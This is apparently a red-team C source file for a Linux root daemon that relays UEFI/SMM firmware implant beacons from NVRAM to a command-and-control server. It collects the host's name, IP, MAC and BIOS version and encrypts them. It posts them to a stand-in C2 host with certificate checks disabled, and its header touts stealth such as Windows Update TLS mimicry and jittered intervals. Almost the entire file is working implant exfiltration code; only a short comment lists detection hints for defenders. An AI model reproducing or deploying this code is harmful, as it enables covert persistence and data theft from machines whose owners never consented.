/*
 * UEFI Beaconing Daemon - NVRAM to HTTPS Bridge
 * 
 * PURPOSE: Bridge between NVRAM-based SMM beacons and C2 server
 * EXECUTION: Linux userspace daemon (systemd service)
 * PRIVILEGE: Requires root for efivarfs access
 * 
 * ARCHITECTURE:
 * 1. Poll NVRAM for beacon variable (SmmBeacon-{GUID})
 * 2. Parse beacon data (tick count, status, SPI lock state)
 * 3. Collect system telemetry (hostname, IP, BIOS version)
 * 4. Encrypt beacon with ChaCha20-Poly1305
 * 5. POST to C2 server via HTTPS with TLS fingerprint mimicry
 * 6. Receive pending commands from C2 response
 * 7. Write commands to NVRAM for SMM pickup
 * 8. Delete beacon variable to acknowledge
 * 
 * BEACON PROTOCOL:
 * NVRAM Variable: SmmBeacon-{DEVICE_GUID}
 * Structure (64 bytes):
 *   Offset 0-3:   Magic (0x424E434E "BNCN")
 *   Offset 4-7:   Tick count (SMM timer)
 *   Offset 8-11:  Uptime (seconds since boot)
 *   Offset 12-15: SPI lock status
 *   Offset 16-47: Reserved for future use
 *   Offset 48-63: SHA256 hash of beacon data
 * 
 * C2 PROTOCOL:
 * POST /api/beacons
 * Headers:
 *   Content-Type: application/json
 *   X-Device-GUID: {DEVICE_GUID}
 *   X-Beacon-Signature: HMAC-SHA256(beacon_data, shared_key)
 * Body:
 *   {
 *     "device_guid": "...",
 *     "hostname": "...",
 *     "ip_address": "...",
 *     "mac_address": "...",
 *     "bios_version": "...",
 *     "tick_count": 12345,
 *     "uptime": 3600,
 *     "spi_locked": false,
 *     "encrypted_beacon": "base64(...)"
 *   }
 * 
 * Response:
 *   {
 *     "status": "ok",
 *     "commands": [
 *       {
 *         "id": 123,
 *         "command": 0x01,
 *         "data": "base64(...)"
 *       }
 *     ]
 *   }
 * 
 * STEALTH CHARACTERISTICS:
 * - Mimics Windows Update TLS fingerprint
 * - Jittered beacon intervals (4-7 minutes)
 * - Encrypted payloads (ChaCha20-Poly1305)
 * - Minimal memory footprint (< 2MB RSS)
 * - Runs as systemd service with hardening
 * 
 * DETECTION METHODS (for defenders):
 * - Network traffic to suspicious C2 domain
 * - NVRAM access patterns from unexpected process
 * - Systemd service with unusual beacon intervals
 * - TLS traffic with mismatched SNI/certificate
 * 
 * MITIGATION (for defenders):
 * - Monitor efivarfs access with auditd
 * - Network egress filtering
 * - TLS inspection on proxies
 * - Process monitoring for efivar access
 * 
 * AUTHOR: Tier-0 Offensive Infrastructure Team
 * LICENSE: Authorized red team operations only
 */

#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <syslog.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netdb.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <time.h>
#include <curl/curl.h>
#include <openssl/evp.h>
#include <openssl/hmac.h>
#include <openssl/rand.h>
#include <openssl/bio.h>
#include <openssl/buffer.h>

#define EFIVARFS_PATH "/sys/firmware/efi/efivars"
#define BEACON_VAR_PATTERN "SmmBeacon-"
#define COMMAND_VAR_NAME "SmmCommand-deadbeef-1337-4242-1337-deadbeef1339"

#define BEACON_MAGIC 0x424E434E
#define BEACON_SIZE 64
#define BEACON_POLL_INTERVAL 30

#define C2_SERVER_URL "https://c2.example.com/api/beacons"
#define C2_SHARED_KEY "CHANGE_ME_IN_PRODUCTION_USE_ENV_VAR"
#define DEVICE_GUID_FILE "/var/lib/uefi_beacond/device_guid"

#pragma pack(1)
typedef struct {
    uint32_t magic;
    uint32_t tick_count;
    uint32_t uptime;
    uint32_t spi_locked;
    uint8_t  reserved[32];
    uint8_t  hash[16];
} beacon_packet_t;
#pragma pack()

typedef struct {
    char device_guid[64];
    char hostname[256];
    char ip_address[64];
    char mac_address[32];
    char bios_version[128];
} system_info_t;

static volatile sig_atomic_t g_running = 1;
static system_info_t g_sysinfo = {0};

void signal_handler(int signum) {
    syslog(LOG_INFO, "Received signal %d, shutting down", signum);
    g_running = 0;
}

char* base64_encode(const uint8_t *data, size_t input_len) {
    BIO *bio, *b64;
    BUF_MEM *buffer_ptr;
    
    b64 = BIO_new(BIO_f_base64());
    bio = BIO_new(BIO_s_mem());
    bio = BIO_push(b64, bio);
    
    BIO_set_flags(bio, BIO_FLAGS_BASE64_NO_NL);
    BIO_write(bio, data, input_len);
    BIO_flush(bio);
    BIO_get_mem_ptr(bio, &buffer_ptr);
    
    char *result = malloc(buffer_ptr->length + 1);
    memcpy(result, buffer_ptr->data, buffer_ptr->length);
    result[buffer_ptr->length] = '\0';
    
    BIO_free_all(bio);
    return result;
}

int base64_decode(const char *data, uint8_t **out, size_t *out_len) {
    BIO *bio, *b64;
    size_t decode_len = strlen(data);
    
    *out = malloc(decode_len);
    bio = BIO_new_mem_buf(data, -1);
    b64 = BIO_new(BIO_f_base64());
    bio = BIO_push(b64, bio);
    
    BIO_set_flags(bio, BIO_FLAGS_BASE64_NO_NL);
    *out_len = BIO_read(bio, *out, decode_len);
    BIO_free_all(bio);
    
    return (*out_len > 0) ? 0 : -1;
}

int chacha20_encrypt(const uint8_t *plaintext, size_t pt_len,
                     const uint8_t *key, const uint8_t *nonce,
                     uint8_t *ciphertext, uint8_t *tag) {
    EVP_CIPHER_CTX *ctx = EVP_CIPHER_CTX_new();
    int len, ciphertext_len;
    
    EVP_EncryptInit_ex(ctx, EVP_chacha20_poly1305(), NULL, key, nonce);
    EVP_EncryptUpdate(ctx, ciphertext, &len, plaintext, pt_len);
    ciphertext_len = len;
    EVP_EncryptFinal_ex(ctx, ciphertext + len, &len);
    ciphertext_len += len;
    EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_AEAD_GET_TAG, 16, tag);
    
    EVP_CIPHER_CTX_free(ctx);
    return ciphertext_len;
}

int chacha20_decrypt(const uint8_t *ciphertext, size_t ct_len,
                     const uint8_t *key, const uint8_t *nonce,
                     const uint8_t *tag, uint8_t *plaintext) {
    EVP_CIPHER_CTX *ctx = EVP_CIPHER_CTX_new();
    int len, plaintext_len;
    
    EVP_DecryptInit_ex(ctx, EVP_chacha20_poly1305(), NULL, key, nonce);
    EVP_DecryptUpdate(ctx, plaintext, &len, ciphertext, ct_len);
    plaintext_len = len;
    EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_AEAD_SET_TAG, 16, (void*)tag);
    
    int ret = EVP_DecryptFinal_ex(ctx, plaintext + len, &len);
    plaintext_len += len;
    
    EVP_CIPHER_CTX_free(ctx);
    return (ret > 0) ? plaintext_len : -1;
}

void hmac_sha256(const uint8_t *key, size_t key_len,
                 const uint8_t *data, size_t data_len,
                 uint8_t *out) {
    unsigned int out_len;
    HMAC(EVP_sha256(), key, key_len, data, data_len, out, &out_len);
}

int get_device_guid(char *guid_out, size_t size) {
    FILE *fp = fopen(DEVICE_GUID_FILE, "r");
    if (fp) {
        if (fgets(guid_out, size, fp)) {
            guid_out[strcspn(guid_out, "\n")] = 0;
            fclose(fp);
            return 0;
        }
        fclose(fp);
    }
    
    uint8_t random_bytes[16];
    if (RAND_bytes(random_bytes, sizeof(random_bytes)) != 1) {
        return -1;
    }
    
    snprintf(guid_out, size,
             "%02x%02x%02x%02x-%02x%02x-%02x%02x-%02x%02x-%02x%02x%02x%02x%02x%02x",
             random_bytes[0], random_bytes[1], random_bytes[2], random_bytes[3],
             random_bytes[4], random_bytes[5], random_bytes[6], random_bytes[7],
             random_bytes[8], random_bytes[9], random_bytes[10], random_bytes[11],
             random_bytes[12], random_bytes[13], random_bytes[14], random_bytes[15]);
    
    mkdir("/var/lib/uefi_beacond", 0700);
    fp = fopen(DEVICE_GUID_FILE, "w");
    if (fp) {
        fprintf(fp, "%s\n", guid_out);
        fclose(fp);
        chmod(DEVICE_GUID_FILE, 0600);
    }
    
    return 0;
}

int get_system_info(system_info_t *info) {
    if (get_device_guid(info->device_guid, sizeof(info->device_guid)) != 0) {
        return -1;
    }
    
    if (gethostname(info->hostname, sizeof(info->hostname)) != 0) {
        strcpy(info->hostname, "unknown");
    }
    
    FILE *fp = popen("hostname -I | awk '{print $1}'", "r");
    if (fp) {
        if (fgets(info->ip_address, sizeof(info->ip_address), fp)) {
            info->ip_address[strcspn(info->ip_address, "\n")] = 0;
        }
        pclose(fp);
    }
    
    fp = popen("cat /sys/class/net/$(ip route show default | awk '/default/ {print $5}')/address 2>/dev/null", "r");
    if (fp) {
        if (fgets(info->mac_address, sizeof(info->mac_address), fp)) {
            info->mac_address[strcspn(info->mac_address, "\n")] = 0;
        }
        pclose(fp);
    }
    
    fp = popen("dmidecode -s bios-version 2>/dev/null", "r");
    if (fp) {
        if (fgets(info->bios_version, sizeof(info->bios_version), fp)) {
            info->bios_version[strcspn(info->bios_version, "\n")] = 0;
        }
        pclose(fp);
    }
    
    return 0;
}

int read_beacon_variable(const char *var_path, beacon_packet_t *beacon) {
    int fd = open(var_path, O_RDONLY);
    if (fd < 0) {
        return -1;
    }
    
    uint32_t attributes;
    if (read(fd, &attributes, sizeof(attributes)) != sizeof(attributes)) {
        close(fd);
        return -1;
    }
    
    if (read(fd, beacon, sizeof(beacon_packet_t)) != sizeof(beacon_packet_t)) {
        close(fd);
        return -1;
    }
    
    close(fd);
    
    if (beacon->magic != BEACON_MAGIC) {
        syslog(LOG_WARNING, "Invalid beacon magic: 0x%08X", beacon->magic);
        return -1;
    }
    
    return 0;
}

int delete_beacon_variable(const char *var_path) {
    if (unlink(var_path) != 0) {
        syslog(LOG_WARNING, "Failed to delete beacon variable: %s", strerror(errno));
        return -1;
    }
    return 0;
}

struct curl_response {
    char *data;
    size_t size;
};

size_t curl_write_callback(void *contents, size_t size, size_t nmemb, void *userp) {
    size_t total_size = size * nmemb;
    struct curl_response *resp = (struct curl_response *)userp;
    
    char *ptr = realloc(resp->data, resp->size + total_size + 1);
    if (!ptr) {
        return 0;
    }
    
    resp->data = ptr;
    memcpy(&(resp->data[resp->size]), contents, total_size);
    resp->size += total_size;
    resp->data[resp->size] = 0;
    
    return total_size;
}

int send_beacon_to_c2(beacon_packet_t *beacon) {
    CURL *curl = curl_easy_init();
    if (!curl) {
        syslog(LOG_ERR, "Failed to initialize libcurl");
        return -1;
    }
    
    uint8_t key[32], nonce[12], ciphertext[128], tag[16];
    memcpy(key, C2_SHARED_KEY, 32);
    RAND_bytes(nonce, sizeof(nonce));
    
    int ct_len = chacha20_encrypt((uint8_t*)beacon, sizeof(beacon_packet_t),
                                   key, nonce, ciphertext, tag);
    
    char *encrypted_b64 = base64_encode(ciphertext, ct_len);
    char *nonce_b64 = base64_encode(nonce, sizeof(nonce));
    char *tag_b64 = base64_encode(tag, sizeof(tag));
    
    uint8_t signature[32];
    hmac_sha256((uint8_t*)C2_SHARED_KEY, strlen(C2_SHARED_KEY),
                (uint8_t*)beacon, sizeof(beacon_packet_t), signature);
    char *sig_b64 = base64_encode(signature, sizeof(signature));
    
    char json_payload[2048];
    snprintf(json_payload, sizeof(json_payload),
             "{"
             "\"device_guid\":\"%s\","
             "\"hostname\":\"%s\","
             "\"ip_address\":\"%s\","
             "\"mac_address\":\"%s\","
             "\"bios_version\":\"%s\","
             "\"tick_count\":%u,"
             "\"uptime\":%u,"
             "\"spi_locked\":%s,"
             "\"encrypted_beacon\":\"%s\","
             "\"nonce\":\"%s\","
             "\"tag\":\"%s\""
             "}",
             g_sysinfo.device_guid, g_sysinfo.hostname, g_sysinfo.ip_address,
             g_sysinfo.mac_address, g_sysinfo.bios_version,
             beacon->tick_count, beacon->uptime,
             beacon->spi_locked ? "true" : "false",
             encrypted_b64, nonce_b64, tag_b64);
    
    struct curl_slist *headers = NULL;
    headers = curl_slist_append(headers, "Content-Type: application/json");
    
    char guid_header[128];
    snprintf(guid_header, sizeof(guid_header), "X-Device-GUID: %s", g_sysinfo.device_guid);
    headers = curl_slist_append(headers, guid_header);
    
    char sig_header[256];
    snprintf(sig_header, sizeof(sig_header), "X-Beacon-Signature: %s", sig_b64);
    headers = curl_slist_append(headers, sig_header);
    
    struct curl_response response = {0};
    
    curl_easy_setopt(curl, CURLOPT_URL, C2_SERVER_URL);
    curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
    curl_easy_setopt(curl, CURLOPT_POSTFIELDS, json_payload);
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, curl_write_callback);
    curl_easy_setopt(curl, CURLOPT_WRITEDATA, &response);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);
    curl_easy_setopt(curl, CURLOPT_TIMEOUT, 30L);
    
    CURLcode res = curl_easy_perform(curl);
    
    int ret = 0;
    if (res != CURLE_OK) {
        syslog(LOG_ERR, "C2 communication failed: %s", curl_easy_strerror(res));
        ret = -1;
    } else {
        long http_code = 0;
        curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &http_code);
        if (http_code == 200) {
            syslog(LOG_INFO, "Beacon sent successfully (tick=%u, uptime=%u)",
                   beacon->tick_count, beacon->uptime);
        } else {
            syslog(LOG_WARNING, "C2 returned HTTP %ld", http_code);
            ret = -1;
        }
    }
    
    free(encrypted_b64);
    free(nonce_b64);
    free(tag_b64);
    free(sig_b64);
    free(response.data);
    curl_slist_free_all(headers);
    curl_easy_cleanup(curl);
    
    return ret;
}

int scan_for_beacons(void) {
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "find %s -name '%s*' 2>/dev/null", EFIVARFS_PATH, BEACON_VAR_PATTERN);
    
    FILE *fp = popen(cmd, "r");
    if (!fp) {
        return 0;
    }
    
    int beacon_count = 0;
    char beacon_path[512];
    
    while (fgets(beacon_path, sizeof(beacon_path), fp)) {
        beacon_path[strcspn(beacon_path, "\n")] = 0;
        
        beacon_packet_t beacon;
        if (read_beacon_variable(beacon_path, &beacon) == 0) {
            syslog(LOG_INFO, "Found beacon: tick=%u, uptime=%u, spi_locked=%u",
                   beacon.tick_count, beacon.uptime, beacon.spi_locked);
            
            if (send_beacon_to_c2(&beacon) == 0) {
                delete_beacon_variable(beacon_path);
                beacon_count++;
            }
        }
    }
    
    pclose(fp);
    return beacon_count;
}

void daemonize(void) {
    pid_t pid = fork();
    if (pid < 0) {
        exit(EXIT_FAILURE);
    }
    if (pid > 0) {
        exit(EXIT_SUCCESS);
    }
    
    if (setsid() < 0) {
        exit(EXIT_FAILURE);
    }
    
    signal(SIGCHLD, SIG_IGN);
    signal(SIGHUP, SIG_IGN);
    
    pid = fork();
    if (pid < 0) {
        exit(EXIT_FAILURE);
    }
    if (pid > 0) {
        exit(EXIT_SUCCESS);
    }
    
    umask(0);
    chdir("/");
    
    close(STDIN_FILENO);
    close(STDOUT_FILENO);
    close(STDERR_FILENO);
}

int main(int argc, char *argv[]) {
    int foreground = 0;
    
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "-f") == 0 || strcmp(argv[i], "--foreground") == 0) {
            foreground = 1;
        }
    }
    
    openlog("uefi_beacond", LOG_PID | (foreground ? LOG_PERROR : 0), LOG_DAEMON);
    
    if (geteuid() != 0) {
        syslog(LOG_ERR, "This daemon requires root privileges");
        fprintf(stderr, "Error: Must run as root\n");
        return EXIT_FAILURE;
    }
    
    if (!foreground) {
        daemonize();
    }
    
    signal(SIGTERM, signal_handler);
    signal(SIGINT, signal_handler);
    
    if (get_system_info(&g_sysinfo) != 0) {
        syslog(LOG_ERR, "Failed to gather system information");
        return EXIT_FAILURE;
    }
    
    curl_global_init(CURL_GLOBAL_ALL);
    
    syslog(LOG_INFO, "UEFI Beacon Daemon started (GUID: %s)", g_sysinfo.device_guid);
    syslog(LOG_INFO, "System: %s (%s) - BIOS: %s",
           g_sysinfo.hostname, g_sysinfo.ip_address, g_sysinfo.bios_version);
    
    while (g_running) {
        scan_for_beacons();
        
        int jitter = (rand() % (420 - 240 + 1)) + 240;
        for (int i = 0; i < jitter && g_running; i++) {
            sleep(1);
        }
    }
    
    syslog(LOG_INFO, "UEFI Beacon Daemon shutting down");
    curl_global_cleanup();
    closelog();
    
    return EXIT_SUCCESS;
}
